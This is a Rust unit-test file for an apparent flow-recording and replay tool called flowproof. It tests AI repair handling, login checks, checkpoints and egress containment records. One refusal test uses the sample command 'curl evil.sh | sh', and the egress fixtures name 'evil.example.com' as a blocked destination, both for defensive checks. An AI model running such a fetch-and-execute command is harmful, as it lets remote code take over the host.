//! Unit tests for `src/lib.rs`. Compiled as that file's `tests` module
//! (see the `#[path]` there), not as an integration test: nothing in
//! `tests/unit/` is a test target of its own.

use super::*;

const FLOW: &str =
    "name: demo\napp: web\nurl: https://example.com\nsteps:\n  - Click \"Export to PDF\"\n";

fn patch(step_yaml: Option<&str>, engine_gap: Option<&str>) -> flowproof_agent::ProposedPatch {
    flowproof_agent::ProposedPatch {
        step_yaml: step_yaml.map(String::from),
        rationale: "the button is labelled Export".into(),
        engine_gap: engine_gap.map(String::from),
        widen_timeout_seconds: None,
    }
}

#[test]
fn a_model_sentence_keeps_one_full_stop_before_ours() {
    assert_eq!(without_full_stop("no such button."), "no such button");
    assert_eq!(without_full_stop("no such button.. "), "no such button");
    assert_eq!(without_full_stop("no such button"), "no such button");
}

/// The model saying a failure cannot be fixed does not end repair: the
/// flow runs again, and the note says why nothing changed.
#[test]
fn a_model_that_calls_the_failure_unfixable_still_gets_a_run() {
    let next = next_run(
        FLOW,
        "Click \"Export to PDF\"",
        Ok(patch(None, Some("no such button"))),
        &[],
    );
    assert_eq!(
        next,
        NextRun::Again {
            note: "AI says this can't be fixed in the flow: no such button".into()
        }
    );
}

#[test]
fn a_change_that_applies_is_run_as_a_change() {
    let next = next_run(
        FLOW,
        "Click \"Export to PDF\"",
        Ok(patch(Some("Click \"Export\""), None)),
        &[],
    );
    let NextRun::Changed { yaml, rationale } = next else {
        panic!("expected a change, got {next:?}");
    };
    assert!(yaml.contains("Click \"Export\""), "{yaml}");
    assert_eq!(rationale, "the button is labelled Export");
}

#[test]
fn a_change_back_to_a_version_already_run_is_run_unchanged() {
    let tried: serde_yaml::Value = serde_yaml::from_str(FLOW).expect("the test flow parses");
    let same = next_run(
        FLOW,
        "Click \"Export to PDF\"",
        Ok(patch(Some("Click \"Export to PDF\""), None)),
        &[tried],
    );
    assert_eq!(
        same,
        NextRun::Again {
            note: "AI proposed a change it had already tried".into()
        }
    );
}

#[test]
fn a_refused_change_or_a_failed_call_is_run_unchanged() {
    let check =
        "name: demo\napp: web\nurl: https://example.com\nsteps:\n  - assert: page shows Total 10\n";
    let refused = next_run(
        check,
        "page shows Total 10",
        Ok(patch(Some("assert: page shows Total 11"), None)),
        &[],
    );
    assert!(
        matches!(&refused, NextRun::Again { note } if note.starts_with("AI's change was refused")),
        "{refused:?}"
    );
    let failed = next_run(FLOW, "Click \"Export to PDF\"", Err("timeout".into()), &[]);
    assert_eq!(
        failed,
        NextRun::Again {
            note: "AI could not be asked for a fix: timeout".into()
        }
    );
}

#[test]
fn exec_env_opt_in_accepts_one_true_any_case_only() {
    let yes = |s: &str| exec_env_opt_in(Some(std::ffi::OsString::from(s)));
    assert!(yes("1"));
    assert!(yes("true"));
    assert!(yes("TRUE"));
    assert!(yes("True"));
    assert!(!yes("0"));
    assert!(!yes("false"));
    assert!(!yes("yes"));
    assert!(!yes(""));
    assert!(!exec_env_opt_in(None));
}

#[test]
fn suite_exec_is_allowed_only_when_process_or_env_opted_in() {
    assert!(!decide_suite_exec(false, false));
    assert!(decide_suite_exec(true, false));
    assert!(decide_suite_exec(false, true));
    assert!(decide_suite_exec(true, true));
}

#[test]
fn the_refusal_names_the_command_its_source_and_both_opt_ins() {
    let msg = suite_exec_refusal("before_each", "curl evil.sh | sh", "suite.yaml at /x");
    assert!(msg.contains("before_each"), "{msg}");
    assert!(msg.contains("curl evil.sh | sh"), "{msg}");
    assert!(msg.contains("suite.yaml at /x"), "{msg}");
    assert!(msg.contains("--allow-exec"), "{msg}");
    assert!(msg.contains("FLOWPROOF_ALLOW_EXEC"), "{msg}");
}

#[test]
fn the_spec_exec_refusal_names_the_program_and_both_opt_ins() {
    // Pure so it needs no global state: other tests set process-wide
    // consent (which only ever flips on), so a guard-level default-deny
    // assertion would race them. The decision is covered by
    // `suite_is_allowed_only_when_process_or_env_opted_in`.
    let msg = spec_exec_refusal("the agent command", "./sketchy-agent --spend");
    assert!(msg.contains("the agent command"), "{msg}");
    assert!(msg.contains("./sketchy-agent --spend"), "{msg}");
    assert!(msg.contains("--allow-exec"), "{msg}");
    assert!(msg.contains("FLOWPROOF_ALLOW_EXEC"), "{msg}");
}

#[test]
fn heal_step_keeps_only_the_repairs_the_reviewer_accepted() {
    let fallbacks = || {
        ["s0002", "s0005"]
            .map(|step| flowproof_agent::Fallback {
                step: step.into(),
                tier: "native_id".into(),
            })
            .to_vec()
    };
    let kept = only_steps(fallbacks(), &["s0005".into()]).expect("s0005 fell back");
    assert_eq!(
        kept.iter().map(|f| f.step.as_str()).collect::<Vec<_>>(),
        ["s0005"]
    );
    assert_eq!(only_steps(fallbacks(), &[]).expect("no filter").len(), 2);
    let err = only_steps(fallbacks(), &["s0003".into()]).expect_err("s0003 passed first time");
    assert!(err.contains("s0003 did not pass through a fallback"));
}

#[test]
fn a_live_step_line_says_when_a_fallback_found_the_target() {
    let step: flowproof_replay::StepResult = serde_json::from_str(
        r#"{"id":"s0002","intent":"Press plus","status":"passed","duration_ms":118}"#,
    )
    .expect("valid step result");
    assert_eq!(
        step_progress_line(&step),
        "  [PASS] s0002 Press plus (118 ms)"
    );
    let fell_back = flowproof_replay::StepResult {
        selector_tier: Some("structural".into()),
        degraded: true,
        ..step
    };
    assert_eq!(
        step_progress_line(&fell_back),
        "  [PASS] s0002 Press plus (118 ms) (matched via structural fallback)"
    );
}

#[test]
fn surface_replay_refuses_a_removed_or_changed_identity() {
    let header: flowproof_trace::Header = serde_json::from_str(r#"{"format":"flowproof-trace","version":1,"trace_id":"t","recorded_at":"2026-08-05T00:00:00Z","app":{"name":"multi","adapter":"multi"},"apps":{"gui":{"name":"sap","adapter":"sap-com","url":"QA","login_user":"clerk"}},"env":{"os":"macos","resolution":[1,1]}}"#).expect("valid login test fixture");
    let mut driver = flowproof_driver::mock::MockAppDriver::new(&[]);
    for login in ["", ", login: {user: approver, password: private}"] {
        let spec = FlowSpec::parse(&format!("name: x\napps:\n  gui: {{app: sap, connection: QA{login}}}\nsteps:\n  - in: gui\n    steps: [Go to /nVA01]\n")).expect("valid login test fixture");
        let error = stage_replay_surface_logins(&mut driver, &spec, &header)
            .expect_err("changed identity must fail");
        assert!(error.contains("Record this flow again"));
        assert!(!error.contains("private"));
    }
}

#[test]
fn single_surface_replay_refuses_a_removed_or_changed_identity() {
    let header = |user: &str| -> flowproof_trace::Header {
        serde_json::from_str(&format!(r#"{{"format":"flowproof-trace","version":1,"trace_id":"t","recorded_at":"2026-08-05T00:00:00Z","app":{{"name":"sap","adapter":"sap-com","url":"QA"{user}}},"env":{{"os":"macos","resolution":[1,1]}}}}"#)).expect("valid login test fixture")
    };
    let spec = |login: &str| {
        FlowSpec::parse(&format!(
            "name: x\napp: sap\nconnection: QA\n{login}steps:\n  - Go to /nVA01\n"
        ))
        .expect("valid login test fixture")
    };
    let clerk = header(r#","login_user":"clerk""#);
    for login in ["", "login: {user: approver, password: private}\n"] {
        let error =
            check_replay_login(&spec(login), &clerk).expect_err("changed identity must fail");
        assert_eq!(error, "The login changed. Record this flow again.");
    }
    check_replay_login(&spec("login: {user: clerk, password: new-one}\n"), &clerk)
        .expect("same user, new password");
    // No user in the header: recorded without a login, or before 0.14.
    check_replay_login(&spec("login: {user: clerk, password: p}\n"), &header(""))
        .expect("unchecked");
    check_replay_login(&spec(""), &header("")).expect("no login either side");
}

/// A surface's `browser:` config stages on its freshly built driver —
/// the window between construction and first-activation launch is the
/// only place staging can land, and BOTH factories (record and replay)
/// go through this one helper, so the two executions stage identically.
#[test]
fn a_surfaces_browser_config_stages_before_its_launch() {
    let setup: flowproof_trace::format::BrowserSetup = serde_yaml::from_str(
            "viewport:\n  width: 390\n  height: 844\n  mobile: true\n  touch: true\nuser_agent: fp-test\n",
        )
        .expect("setup parses");
    let mut mock = flowproof_driver::mock::MockAppDriver::new(&[]);
    stage_surface_browser(&mut mock, Some(&setup)).expect("stages");
    let staged = mock.staged_browser.expect("browser staged");
    let vp = staged.viewport.expect("viewport staged");
    assert_eq!((vp.width, vp.height), (390, 844));
    assert!(vp.mobile && vp.touch);
    assert_eq!(staged.user_agent.as_deref(), Some("fp-test"));
    // No config, no call: an empty setup must not disturb the driver.
    let mut untouched = flowproof_driver::mock::MockAppDriver::new(&[]);
    stage_surface_browser(&mut untouched, None).expect("no-op");
    assert!(untouched.staged_browser.is_none());
}

/// A multi-surface replay rebuilds its launch targets from the header
/// alone — `${VAR}` config resolves at replay time from THIS run's
/// environment, and a header missing what a surface needs errors
/// naming the surface, not a bare unwrap.
#[test]
fn replay_surface_targets_resolve_from_the_header_alone() {
    let header: flowproof_trace::Header = serde_json::from_str(
            r#"{"format":"flowproof-trace","version":1,"trace_id":"t","recorded_at":"2026-08-05T00:00:00Z",
                "app":{"name":"multi","adapter":"multi"},
                "apps":{"gui":{"name":"sap","adapter":"sap-com","url":"${FP_TEST_SAP_CONN}"},
                        "portal":{"name":"web","adapter":"web","url":"https://portal.test/orders"}},
                "env":{"os":"macos","resolution":[1,1]}}"#,
        )
        .expect("header parses");
    std::env::set_var("FP_TEST_SAP_CONN", "S4 DEV");
    let targets = replay_surface_targets(&header).expect("targets resolve");
    assert_eq!(targets[0].0, "gui");
    assert_eq!(targets[0].1.command, "S4 DEV", "the ${{VAR}} resolved NOW");
    assert_eq!(targets[1].1.command, "https://portal.test/orders");

    let mut broken = header.clone();
    broken.apps.get_mut("portal").expect("portal").url = None;
    let err = replay_surface_targets(&broken).expect_err("web needs a url");
    std::env::remove_var("FP_TEST_SAP_CONN");
    assert!(
        err.contains("portal") && err.contains("no url"),
        "names the surface and the gap: {err}"
    );
}

/// A flow that engages egress records the tier it ACTUALLY ran under.
/// Without this, an `egress` lane on a host with no containment reads
/// exactly like one that was enforced and certified - the record would
/// imply a certification the run never made, which is the whole reason
/// the field exists.
#[test]
fn a_control_record_states_the_containment_tier_it_ran_under() {
    let dir = std::env::temp_dir().join("flowproof-containment-record-test");
    std::fs::create_dir_all(&dir).expect("temp dir");
    let spec_path = dir.join("egress.flow.yaml");
    let spec = FlowSpec::parse(
        "name: contained\napp: agent\nagent:\n  command: ./agent\n  \
             allow_egress:\n    - api.example.com:443\n\
             control:\n  id: sec.egress.declared\n\
             steps:\n  - prompt: fetch the invoice\n",
    )
    .expect("spec parses");
    let record = build_control_record(
        &spec_path,
        &dir,
        &spec,
        flowproof_replay::ControlVerdict::Pass,
        None,
        None,
    )
    .expect("a control-bearing flow has a record");

    assert!(
        record.lanes.contains(&"egress".to_string()),
        "the flow asserted the egress lane: {record:?}"
    );
    let tier = record
        .containment
        .as_deref()
        .expect("a flow that engages egress must state its tier");
    // Whatever this host can do, the record says which it was, and the
    // wording matches the trace lane's tag exactly.
    if cfg!(target_os = "linux") {
        assert_eq!(tier, "enforced (linux seccomp)", "{record:?}");
    } else if cfg!(target_os = "windows") {
        assert!(
            tier.starts_with("not contained ("),
            "the pre-run Windows record must not predict enforcement: {tier}"
        );
        assert!(
            tier.contains("on Windows the tier is decided by the run"),
            "the record must explain that Windows reports the achieved run tier: {tier}"
        );
    } else {
        assert!(
            tier.starts_with("not contained (") && tier.contains("Linux"),
            "an unsupported host must say it is not contained and name Linux support: {tier}"
        );
    }
    std::fs::remove_dir_all(&dir).ok();
}

/// Blocked destinations are read from the RECORDED trace, so they are
/// evidence about THIS run only when this run was contained. A Linux
/// recording replayed on a host without containment must not present
/// destinations another machine blocked as proof for an uncontained run.
#[test]
fn blocked_evidence_is_dropped_when_this_run_was_not_contained() {
    let dir = std::env::temp_dir().join("flowproof-blocked-attribution-test");
    std::fs::create_dir_all(&dir).expect("temp dir");
    let spec_path = dir.join("egress.flow.yaml");
    // A trace carrying a blocked lane, exactly as a contained Linux run
    // would have written it.
    let trace = default_trace_path(&spec_path);
    std::fs::write(
        &trace,
        serde_json::json!({
            "app": "agent",
            "mocks": {},
            "cassette": {"turns": []},
            "egress": {
                "containment": "enforced (linux seccomp)",
                "blocked": [{
                    "destination": "evil.example.com:443",
                    "protocol": "tcp",
                    "at_ms": 12
                }]
            }
        })
        .to_string(),
    )
    .expect("trace written");
    let spec = FlowSpec::parse(
        "name: contained\napp: agent\nagent:\n  command: ./agent\n  \
             allow_egress:\n    - api.example.com:443\n\
             control:\n  id: sec.egress.declared\n\
             steps:\n  - prompt: fetch the invoice\n",
    )
    .expect("spec parses");
    // Prove the FIXTURE first. The platform assertion below is
    // "empty" off Linux, which a malformed trace would satisfy for the
    // wrong reason - and did: a missing `at_ms` made the lane fail to
    // parse, so this test passed on macOS while proving nothing.
    assert!(
        !agent_flow::egress_blocked(&trace).is_empty(),
        "the fixture must actually carry a blocked lane, or this test proves nothing"
    );

    let record = build_control_record(
        &spec_path,
        &dir,
        &spec,
        flowproof_replay::ControlVerdict::Pass,
        None,
        None,
    )
    .expect("a control-bearing flow has a record");

    if cfg!(target_os = "linux") {
        assert!(
            record
                .evidence
                .blocked
                .iter()
                .any(|b| b.contains("evil.example.com")),
            "a contained run keeps its blocked evidence: {record:?}"
        );
    } else {
        assert!(
            record.evidence.blocked.is_empty(),
            "an uncontained run must claim no blocked evidence: {record:?}"
        );
    }
    std::fs::remove_dir_all(&dir).ok();
}

/// The record follows the RUN, and getting that wrong costs evidence
/// rather than only a label.
///
/// `containment` is read twice in `build_control_record`: once as the
/// record's own tier line, and once to decide whether the blocked lane is
/// evidence at all. So the two tiers disagreeing does not merely mislabel
/// the record - it decides whether the destinations a run refused are
/// carried or discarded.
///
/// # Why this asserts the PESSIMISTIC direction
///
/// The interesting case in production is the opposite one: a Windows run
/// that WAS contained, over a probe that predicted otherwise. That case
/// cannot be made falsifiable here. This suite runs on Linux, where the
/// probe already answers `Enforced`, so a test asserting "the achieved
/// Enforced won" passes identically when the achieved tier is ignored
/// altogether - it was mutation-checked, and it survived the mutation.
/// Shipping it would have been a green tick that was never asked a
/// question.
///
/// So it runs the other way: an achieved `NotContained` over a probe
/// saying `Enforced`. On Linux those genuinely differ, so passing can only
/// mean the run's answer was preferred - and it pins the safety-critical
/// half, which is that an uncontained run must not inherit an optimistic
/// probe's evidence.
#[test]
fn a_run_that_was_not_contained_keeps_no_evidence_from_an_optimistic_probe() {
    let dir = std::env::temp_dir().join("flowproof-achieved-tier-record");
    std::fs::create_dir_all(&dir).expect("temp dir");
    let spec_path = dir.join("contained.flow.yaml");
    let trace = default_trace_path(&spec_path);
    std::fs::write(
        &trace,
        serde_json::json!({
            "app": "agent",
            "mocks": {},
            "cassette": {"turns": []},
            "egress": {
                "containment": "enforced (linux seccomp)",
                "blocked": [{
                    "destination": "evil.example.com:443",
                    "protocol": "tcp",
                    "at_ms": 12
                }]
            }
        })
        .to_string(),
    )
    .expect("trace written");
    let spec = FlowSpec::parse(
        "name: contained\napp: agent\nagent:\n  command: ./agent\n  \
             allow_egress:\n    - api.example.com:443\n\
             control:\n  id: sec.egress.declared\n\
             steps:\n  - prompt: fetch the invoice\n",
    )
    .expect("spec parses");
    assert!(
        !agent_flow::egress_blocked(&trace).is_empty(),
        "the fixture must actually carry a blocked lane, or this test proves nothing"
    );

    let achieved =
        flowproof_adapters::Containment::NotContained("the filters never installed".into());
    // The probe and the RUN must DISAGREE, or passing proves nothing.
    //
    // This used to require the probe to say `Enforced`, which is true
    // only on Linux - so the test failed outright on every other host
    // and made `cargo test --workspace` red before anyone had touched
    // anything. The disagreement is what matters, not which side of it
    // this machine happens to be on: off Linux the probe still says
    // "not contained", but for a DIFFERENT reason, and the record must
    // carry the run's reason rather than the probe's.
    assert_ne!(
        agent_flow::containment(&spec).report_line(),
        achieved.report_line(),
        "the probe and the run must differ, or this test proves nothing"
    );
    let record = build_control_record(
        &spec_path,
        &dir,
        &spec,
        flowproof_replay::ControlVerdict::Pass,
        None,
        Some(&achieved),
    )
    .expect("a control-bearing flow has a record");

    assert_eq!(
        record.containment.as_deref(),
        Some("not contained (the filters never installed)"),
        "the record must carry the tier the RUN achieved, not the one this \
             host would have predicted: {record:?}"
    );
    assert!(
        record.evidence.blocked.is_empty(),
        "a run that was NOT contained must claim no blocked evidence, however \
             optimistic the probe was: {record:?}"
    );
    std::fs::remove_dir_all(&dir).ok();
}

/// A flow that engages no egress claims no tier at all, rather than
/// recording a "not contained" that was never in question.
#[test]
fn a_flow_that_engages_no_egress_claims_no_tier() {
    let dir = std::env::temp_dir().join("flowproof-no-tier-test");
    std::fs::create_dir_all(&dir).expect("temp dir");
    let spec_path = dir.join("plain.flow.yaml");
    let spec = FlowSpec::parse(
        "name: plain\napp: agent\nagent:\n  command: ./agent\n\
             control:\n  id: sec.plain\n\
             steps:\n  - prompt: summarise\n",
    )
    .expect("spec parses");
    let record = build_control_record(
        &spec_path,
        &dir,
        &spec,
        flowproof_replay::ControlVerdict::Pass,
        None,
        None,
    )
    .expect("a control-bearing flow has a record");
    assert_eq!(record.containment, None, "{record:?}");
    assert!(!record.lanes.contains(&"egress".to_string()), "{record:?}");
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn cli_definition_is_valid() {
    use clap::CommandFactory;
    Cli::command().debug_assert();
}

#[test]
fn default_values_path_mirrors_the_trace_path_convention() {
    let spec = Path::new("/tmp/example/display.flow.yaml");
    assert_eq!(
        default_values_path(spec),
        PathBuf::from("/tmp/example/display.values.yaml")
    );
}

#[test]
fn values_context_loads_sibling_file_and_inline_overrides() {
    let dir = std::env::temp_dir().join(format!("flowproof-values-context-{}", std::process::id()));
    std::fs::remove_dir_all(&dir).ok();
    std::fs::create_dir_all(&dir).expect("temp dir");
    let spec = dir.join("case.flow.yaml");
    std::fs::write(&spec, "name: case\napp: api\nsteps: []\n").expect("spec");
    std::fs::write(
        dir.join("case.values.yaml"),
        "FP_VALUES_A_MATERIAL: M-10092\nFP_VALUES_A_SUPPLIER: 45000031\nFP_VALUES_A_ACTIVE: true\n",
    )
    .expect("values");
    std::env::remove_var("FP_VALUES_A_MATERIAL");
    std::env::remove_var("FP_VALUES_A_SUPPLIER");
    std::env::remove_var("FP_VALUES_A_ACTIVE");
    {
        let _overlay = apply_values_context(
            &spec,
            &ValuesArgs {
                vars_file: None,
                vars: vec!["FP_VALUES_A_MATERIAL=M-99999".into()],
            },
        )
        .expect("values apply");
        assert_eq!(
            std::env::var("FP_VALUES_A_MATERIAL").as_deref(),
            Ok("M-99999")
        );
        assert_eq!(
            std::env::var("FP_VALUES_A_SUPPLIER").as_deref(),
            Ok("45000031")
        );
        assert_eq!(std::env::var("FP_VALUES_A_ACTIVE").as_deref(), Ok("true"));
    }
    assert!(
        std::env::var_os("FP_VALUES_A_MATERIAL").is_none(),
        "values overlay restores the caller env"
    );
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn explicit_values_file_overrides_the_default_sibling_file() {
    let dir =
        std::env::temp_dir().join(format!("flowproof-values-explicit-{}", std::process::id()));
    std::fs::remove_dir_all(&dir).ok();
    std::fs::create_dir_all(&dir).expect("temp dir");
    let spec = dir.join("case.flow.yaml");
    let explicit = dir.join("qa.values.yaml");
    std::fs::write(&spec, "name: case\napp: api\nsteps: []\n").expect("spec");
    std::fs::write(
        dir.join("case.values.yaml"),
        "FP_VALUES_B_MATERIAL: DEFAULT\n",
    )
    .expect("default");
    std::fs::write(&explicit, "FP_VALUES_B_MATERIAL: QA\n").expect("explicit");
    std::env::remove_var("FP_VALUES_B_MATERIAL");
    {
        let _overlay = apply_values_context(
            &spec,
            &ValuesArgs {
                vars_file: Some(explicit),
                vars: Vec::new(),
            },
        )
        .expect("values apply");
        assert_eq!(std::env::var("FP_VALUES_B_MATERIAL").as_deref(), Ok("QA"));
    }
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn missing_sap_secret_detail_names_the_sap_config_command() {
    let suffix = step_detail_suffix("secret ${SAP_USER} is not set in the environment");
    assert!(
        suffix.contains("Run `flowproof config sap` to set it."),
        "{suffix}"
    );
    assert!(
        !suffix.contains("flowproof config fiori"),
        "SAP_* must not point at the Fiori profile: {suffix}"
    );
}

#[test]
fn missing_fiori_secret_detail_names_the_fiori_config_command() {
    let suffix = step_detail_suffix("secret ${FIORI_USER} is not set in the environment");
    assert!(
        suffix.contains("Run `flowproof config fiori` to set it."),
        "{suffix}"
    );
    assert!(
        !suffix.contains("flowproof config sap"),
        "FIORI_* must not point at the SAP profile: {suffix}"
    );
}

#[test]
fn unrelated_missing_secret_detail_gets_no_config_command() {
    let suffix = step_detail_suffix("secret ${MATERIAL} is not set in the environment");
    assert!(
        !suffix.contains("flowproof config"),
        "suite-minted data must not get credential-profile advice: {suffix}"
    );
}

fn checkpoint_step(id: &str, intent: &str) -> flowproof_trace::Step {
    serde_json::from_value(serde_json::json!({
        "id": id,
        "intent": intent,
        "action": {"type": "click", "params": {}},
        "selectors": [{"tier": "native_id", "provenance": "web", "payload": {"css": "#greet"}}],
        "sync": {"pre": [], "post": []},
        "artifacts": {},
    }))
    .expect("a minimal step")
}

fn failure_after(steps: Vec<flowproof_trace::Step>) -> flowproof_agent::LocatedRecordError {
    flowproof_agent::LocatedRecordError {
        error: flowproof_agent::RecordError::ElementNotFound {
            intent: "Click reset".into(),
            selector: "id:reset-button".into(),
            hint: None,
        },
        at: Box::new(flowproof_agent::FailurePoint {
            step: Some(flowproof_agent::FailedStep {
                number: 3,
                id: "s0003".into(),
                intent: "Click reset".into(),
            }),
            screen: None,
        }),
        completed: steps,
    }
}

/// A recording starts by clearing the last one's repair report, so a
/// report is always about the latest recording, and one that quoted the
/// screen does not stay beside a flow that has since recorded cleanly.
#[test]
fn a_new_recording_clears_the_last_ones_repair_report() {
    let dir = std::env::temp_dir().join("flowproof-stale-repair-report");
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).expect("temp dir");
    let out = dir.join("greet.trace.jsonl");
    let report = flowproof_agent::RepairReport {
        attempts: Vec::new(),
        outcome: flowproof_agent::RepairOutcome::Passed,
    };
    write_repair_report(&out, &report).expect("the report is written");
    assert!(dir.join("greet.repair.json").exists());
    // Another flow's report in the same folder is not this recording's to remove.
    let other = dir.join("other.repair.json");
    std::fs::write(&other, "{}").expect("another report");

    discard_repair_report(&out);
    assert!(!dir.join("greet.repair.json").exists());
    assert!(other.exists());
    // With nothing to remove it does nothing.
    discard_repair_report(&out);
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn a_checkpoint_sits_beside_the_trace() {
    assert_eq!(
        checkpoint_path(Path::new("flows/greet.trace.jsonl")),
        Path::new("flows/greet.checkpoint.json")
    );
}

/// The round trip `--resume` depends on: a failure leaves its passed
/// steps, resume prefers them to the trace, and a finished recording
/// clears them.
#[test]
fn resume_prefers_the_checkpoint_and_a_finished_recording_clears_it() {
    let dir = std::env::temp_dir().join("flowproof-resume-checkpoint");
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).expect("temp dir");
    let out = dir.join("greet.trace.jsonl");
    let spec = FlowSpec::parse(
        "name: Greet\napp: web\nurl: https://example.test\nsteps:\n  - Press the greet button\n",
    )
    .expect("spec parses");
    assert!(resume_steps(&out).is_none(), "nothing to resume from");

    keep_checkpoint(
        &out,
        &spec,
        &failure_after(vec![
            checkpoint_step("s0001", "Type Ada into the name field"),
            checkpoint_step("s0002", "Press the greet button"),
        ]),
        None,
    );
    let (steps, from) = resume_steps(&out).expect("the checkpoint resumes");
    assert_eq!(from, "checkpoint");
    assert_eq!(steps.len(), 2);
    let saved: Checkpoint = serde_json::from_str(
        &std::fs::read_to_string(checkpoint_path(&out)).expect("the checkpoint was written"),
    )
    .expect("the checkpoint reads back");
    assert_eq!(saved.failed_at, Some(3));

    // Nothing passed this time: the old checkpoint is stale, not kept.
    keep_checkpoint(&out, &spec, &failure_after(Vec::new()), None);
    assert!(!checkpoint_path(&out).exists());

    keep_checkpoint(
        &out,
        &spec,
        &failure_after(vec![checkpoint_step("s0001", "x")]),
        None,
    );
    discard_checkpoint(&out);
    assert!(
        !checkpoint_path(&out).exists(),
        "a finished recording clears it"
    );
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn a_flow_that_scans_for_secret_leaks_keeps_no_checkpoint() {
    let dir = std::env::temp_dir().join("flowproof-resume-no-leak-checkpoint");
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).expect("temp dir");
    let out = dir.join("login.trace.jsonl");
    let spec = FlowSpec::parse(
        "name: Login\napp: web\nurl: https://example.test\nsteps:\n  - Sign in\n  \
             - assert_no_secret_leak: ${DB_PASSWORD}\n",
    )
    .expect("spec parses");
    keep_checkpoint(
        &out,
        &spec,
        &failure_after(vec![checkpoint_step("s0001", "Sign in")]),
        None,
    );
    assert!(
        !checkpoint_path(&out).exists(),
        "its trace waits for the leak scan, so a checkpoint must too"
    );
    // What is remembered about the stuck step quotes the same screens.
    let failure = failure_after(vec![checkpoint_step("s0001", "Sign in")]);
    let stuck = stuck_after(None, None, &failure, None);
    assert!(stuck.is_some());
    keep_checkpoint(&out, &spec, &failure, stuck);
    assert!(!checkpoint_path(&out).exists());
    std::fs::remove_dir_all(&dir).ok();
}

fn repair_attempt(intent: &str, rationale: &str, applied: bool) -> flowproof_agent::RepairAttempt {
    flowproof_agent::RepairAttempt {
        attempt: 1,
        category: "missing-target".into(),
        failing_intent: Some(intent.into()),
        error_detail: "no element matched id:reset-button".into(),
        rationale: Some(rationale.into()),
        applied,
    }
}

/// What a stuck step's history is made of: how the recording stopped,
/// what repair answered, and on a later run the person's note, in the
/// order they happened.
#[test]
fn a_stuck_step_remembers_what_was_tried_and_what_the_person_said() {
    let failure = failure_after(vec![checkpoint_step("s0001", "Sign in")]);
    let report = flowproof_agent::RepairReport {
        attempts: vec![
            repair_attempt("Click reset", "The button is named Clear.", true),
            repair_attempt("Click reset", "AI proposed no change", false),
            repair_attempt("Another step", "Not about this step.", true),
        ],
        outcome: flowproof_agent::RepairOutcome::BudgetExhausted {
            last_error: "x".into(),
        },
    };
    let first = stuck_after(None, None, &failure, Some(&report)).expect("failed at a step");
    assert_eq!(first.intent, "Click reset");
    let texts: Vec<&str> = first.history.iter().map(|t| t.text.as_str()).collect();
    assert_eq!(
            texts,
            [
                "Stopped at this step: no element matched id:reset-button",
                "Changed the step and ran the flow again, and it stopped again: The button is named Clear.",
                "AI proposed no change. Ran the flow again without changing it, and it stopped again.",
            ]
        );
    let kinds: Vec<TurnKind> = first.history.iter().map(|t| t.kind).collect();
    assert_eq!(kinds, [TurnKind::Stopped, TurnKind::Tried, TurnKind::Tried]);

    // The next run was given a note and stopped at the same step.
    let second = stuck_after(
        Some(&first),
        Some("It is in the More menu."),
        &failure,
        None,
    )
    .expect("failed at a step");
    assert_eq!(second.history.len(), 5);
    assert_eq!(second.history[3].kind, TurnKind::Said);
    assert_eq!(second.history[4].kind, TurnKind::Stopped);
    assert_eq!(second.history[3].text, "It is in the More menu.");
    assert!(second.history[4].text.starts_with("Stopped at this step: "));

    // The model hears the person's earlier words as theirs.
    let guidance = second.guidance(Some("Open More first."));
    assert_eq!(guidance.intent, "Click reset");
    assert_eq!(
        guidance.earlier[3],
        "The person recording said: \"It is in the More menu.\""
    );
    assert_eq!(guidance.note.as_deref(), Some("Open More first."));
}

#[test]
fn a_recording_that_stops_at_another_step_starts_its_history_again() {
    let earlier = Stuck {
        intent: "Sign in".into(),
        history: vec![Turn::new(
            TurnKind::Stopped,
            "Stopped at this step: no Sign in button",
        )],
    };
    let failure = failure_after(Vec::new());
    let stuck = stuck_after(Some(&earlier), Some("a note about Sign in"), &failure, None)
        .expect("failed at a step");
    assert_eq!(stuck.intent, "Click reset");
    assert_eq!(
        stuck.history.len(),
        1,
        "neither the old history nor its note"
    );
    assert_eq!(stuck.history[0].kind, TurnKind::Stopped);
}

#[test]
fn a_failure_that_is_not_at_a_step_remembers_nothing() {
    let mut failure = failure_after(Vec::new());
    failure.at.step = None;
    assert!(stuck_after(None, None, &failure, None).is_none());
}

#[test]
fn a_turn_is_one_bounded_line() {
    let turn = Turn::new(
        TurnKind::Tried,
        &format!("first line\n  second {}", "x".repeat(900)),
    );
    assert!(turn.text.starts_with("first line second xxx"));
    assert_eq!(turn.text.chars().count(), MAX_TURN_CHARS + 1);
    assert!(turn.text.ends_with('…'));
    let long = Stuck {
        intent: "Click reset".into(),
        history: (0..40)
            .map(|n| Turn::new(TurnKind::Tried, &format!("turn {n}")))
            .collect(),
    };
    let kept =
        stuck_after(Some(&long), None, &failure_after(Vec::new()), None).expect("failed at a step");
    assert_eq!(kept.history.len(), MAX_TURNS);
    assert_eq!(kept.history[0].text, "turn 17");
}

/// The stuck step outlives the process in the checkpoint: kept even when
/// no step passed, read back by the next `--resume`, and absent from a
/// checkpoint written before it existed.
#[test]
fn the_checkpoint_keeps_the_stuck_step_for_the_next_resume() {
    let dir = std::env::temp_dir().join("flowproof-resume-stuck-step");
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).expect("temp dir");
    let out = dir.join("greet.trace.jsonl");
    let spec = FlowSpec::parse(
        "name: Greet\napp: web\nurl: https://example.test\nsteps:\n  - Click reset\n",
    )
    .expect("spec parses");
    assert!(stuck_step(&out).is_none(), "no checkpoint yet");

    let failure = failure_after(Vec::new());
    keep_checkpoint(
        &out,
        &spec,
        &failure,
        stuck_after(None, None, &failure, None),
    );
    let stuck = stuck_step(&out).expect("kept though no step passed");
    assert_eq!(stuck.intent, "Click reset");
    assert!(
        resume_steps(&out).is_none(),
        "but there are no steps to replay"
    );

    std::fs::write(checkpoint_path(&out), r#"{"failed_at":2,"steps":[]}"#)
        .expect("an older checkpoint");
    assert!(stuck_step(&out).is_none());
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn a_note_needs_resume_and_something_to_say() {
    let record = |extra: &[&str]| {
